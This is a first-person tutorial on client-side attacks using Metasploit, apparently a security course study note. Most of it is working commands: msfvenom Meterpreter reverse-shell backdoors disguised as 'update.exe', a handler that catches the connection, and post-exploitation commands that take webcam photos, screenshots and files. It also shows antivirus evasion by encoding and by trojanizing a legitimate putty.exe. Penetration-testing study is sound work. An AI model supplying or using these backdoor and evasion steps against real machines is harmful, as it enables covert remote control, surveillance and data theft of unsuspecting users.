# Gaining Access - Client Side Attacks

## Introduction to Client-Side Attacks

If the server is patched and nothing is exploitable remotely, I go after the user instead. Client-side attacks don't target services — they target people.

The idea: get the target to execute something. That could be opening a file, clicking a link, or running a program. Once they do, my payload runs on their machine.

Common delivery methods:
- Email with a malicious attachment
- A link to a fake/compromised website
- A trojanized file disguised as something legitimate

---

## Backdoors and Payloads Basics

### What is a backdoor?

A backdoor is a program that, when run on a target machine, opens a persistent connection back to my machine. It gives me remote access without requiring any ongoing exploit — the target just needs to run it once.

### What is a payload?

In Metasploit terms, a payload is the code that runs on the target after exploitation. For client-side attacks, the payload is usually embedded in a file or executable.

### Payload types

| Type | How it works |
|---|---|
| Staged | Small initial stager connects back, then downloads the full payload |
| Stageless | Full payload is embedded in the file — larger but no callback needed |
| Meterpreter | Advanced payload with a rich command set — file management, screenshots, keylogger, pivoting |

### Reverse vs Bind

- **Reverse** — target connects to me. Better for bypassing firewalls (outbound connections are usually allowed).
- **Bind** — I connect to the target. Works if the target has a static IP and no firewall.

---

## Creating Your Own Backdoor

`msfvenom` is the tool for generating payloads/backdoors. It's part of the Metasploit framework.

```bash
# Basic syntax
msfvenom -p <payload> LHOST=<my IP> LPORT=<my port> -f <format> -o <output file>

# Example — Windows executable backdoor
msfvenom -p windows/meterpreter/reverse_tcp \
         LHOST=192.168.1.100 \
         LPORT=4444 \
         -f exe \
         -o backdoor.exe
```

### Common payload options

| Target OS | Payload |
|---|---|
| Windows (32-bit) | `windows/meterpreter/reverse_tcp` |
| Windows (64-bit) | `windows/x64/meterpreter/reverse_tcp` |
| Linux | `linux/x86/meterpreter/reverse_tcp` |
| macOS | `osx/x86/shell_reverse_tcp` |
| Android | `android/meterpreter/reverse_tcp` |

### Common formats

```bash
-f exe      # Windows executable
-f elf      # Linux executable
-f apk      # Android app
-f py       # Python script
-f raw      # Raw shellcode
```

---

## Listening for Backdoor Connections

After creating and delivering the backdoor, I need a listener ready to catch the reverse connection when the target runs the file.

```bash
msfconsole

use exploit/multi/handler
set PAYLOAD windows/meterpreter/reverse_tcp
set LHOST 192.168.1.100     # my IP
set LPORT 4444              # must match what I used in msfvenom
run
```

The handler sits and waits. The moment the target runs the backdoor, the connection comes in and I get a Meterpreter session.

```
[*] Started reverse TCP handler on 192.168.1.100:4444
[*] Sending stage (175174 bytes) to 192.168.1.X
[*] Meterpreter session 1 opened
meterpreter >
```

---

## Hacking Windows 11 Using Your Own Backdoor

The process end-to-end:

```bash
# 1. Generate the backdoor
msfvenom -p windows/x64/meterpreter/reverse_tcp \
         LHOST=192.168.1.100 \
         LPORT=4444 \
         -f exe \
         -o update.exe

# 2. Set up the listener
msfconsole
use exploit/multi/handler
set PAYLOAD windows/x64/meterpreter/reverse_tcp
set LHOST 192.168.1.100
set LPORT 4444
run

# 3. Deliver the file to the target (in the lab — copy it to the Windows VM)
# In real scenarios: email, USB, fake download page, etc.

# 4. Target runs the file → Meterpreter session opens
```

From the Meterpreter session:

```bash
sysinfo          # OS and hostname
getuid           # current user
shell            # drop into a system shell
screenshot       # take a screenshot
webcam_snap      # take a webcam photo
upload file.txt  # upload a file to target
download file.txt # download from target
```

---

## How to Bypass Anti-Virus Programs

Most AV products will detect a plain msfvenom payload immediately. The signature is well-known.

### Encoding

Encoding scrambles the payload to change its byte signature. Metasploit includes encoders:

```bash
# List encoders
msfvenom -l encoders

# Encode with shikata_ga_nai (x86 XOR polymorphic)
msfvenom -p windows/meterpreter/reverse_tcp \
         LHOST=192.168.1.100 LPORT=4444 \
         -e x86/shikata_ga_nai -i 10 \
         -f exe -o encoded.exe
```

`-i 10` means encode 10 iterations. More iterations = more obfuscation but also bigger file.

> Simple encoding often still gets caught by modern AV. AV vendors have signatures for all the common encoders too.

### More effective approaches

- **Custom templates** — embed payload in a legitimate executable (`-x template.exe -k`)
- **Obfuscation tools** — tools like Veil, Shellter, or Unicorn generate AV-evading payloads
- **Compile custom code** — write a C program that loads the shellcode at runtime

```bash
# Inject payload into an existing legitimate executable
msfvenom -p windows/meterpreter/reverse_tcp \
         LHOST=192.168.1.100 LPORT=4444 \
         -x /path/to/putty.exe -k \
         -f exe -o putty_backdoored.exe
```

```bash
# Using Veil (requires separate install)
sudo apt install veil
veil
```

> AV evasion is a cat-and-mouse game. No technique is permanent. What evades today may be detected tomorrow.

---


_@kayShahbaaz (kayn0x)_
